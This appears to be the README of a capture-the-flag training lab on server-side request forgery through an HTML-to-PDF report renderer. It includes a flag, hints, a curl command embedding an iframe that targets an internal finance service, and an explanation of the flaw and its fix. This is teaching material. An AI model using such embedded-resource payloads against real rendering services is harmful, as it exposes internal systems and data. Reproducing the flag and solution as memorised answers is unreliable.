# SSRF via HTML-to-PDF Rendering — Easy

**Category:** 04-ssrf
**Stack:** Node.js / Express
**Difficulty:** Easy — the renderer fetches any embedded resource with no restriction

## Objective

ReportGen renders your submitted HTML into a PDF report. Embed a
reference to the internal finance service and get its content back in
the render's resource manifest.

Flag: `FLAG{html_render_ssrf_iframe_easy_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 12501
```

Visit: `http://localhost:12501`

## Real-World Context

"Turn this HTML into a PDF/screenshot" is an extremely common real
feature — invoices, reports, shareable link previews, email template
rendering. Every such feature runs some kind of rendering engine
(wkhtmltopdf, Puppeteer/headless Chrome, Electron) over attacker-
influenced HTML, and that engine will dutifully fetch every resource
the page references in order to draw it — exactly like a real browser
would, because under the hood, it basically is one. This SSRF source
is distinct from a simple "paste a URL" field: the attacker's input is
a whole document, and the fetch is a side effect of rendering it.

## Tools to Use

- **Burp Suite** (Repeater) — submit HTML bodies and inspect the
  resource manifest in the response
- **curl** — `--data-binary` to post raw HTML directly

## Hints

1. Anything that causes the renderer to load an external resource
   works — an `<iframe>` or an `<img>` tag with a `src` pointing
   internally.
2. The internal finance service is on `localhost:19501`.

## Curl Hints

```bash
curl -s -X POST http://localhost:12501/generate-report \
  -H "Content-Type: text/html" \
  --data-binary '<h1>Report</h1><iframe src="http://localhost:19501/finance/q3-report"></iframe>'
```

## What's Actually Happening (read after solving)

```js
const resourceRegex = /<(?:iframe|img)[^>]+src="([^"]+)"/g;
// fetches every match, no restriction at all   🚨
```

The renderer treats every resource reference in the submitted document
as fully trusted — exactly as a browser rendering a page from a trusted
site would. The difference here is the HTML itself is attacker-
controlled, so every resource reference is too. The fix is the same
theme as everywhere else in this category: restrict what the rendering
engine is allowed to fetch — ideally by running it in a network-isolated
environment with no route to internal services at all, since
application-level filtering of "what counts as a resource reference" in
HTML/CSS is notoriously incomplete (as the next two tiers show).
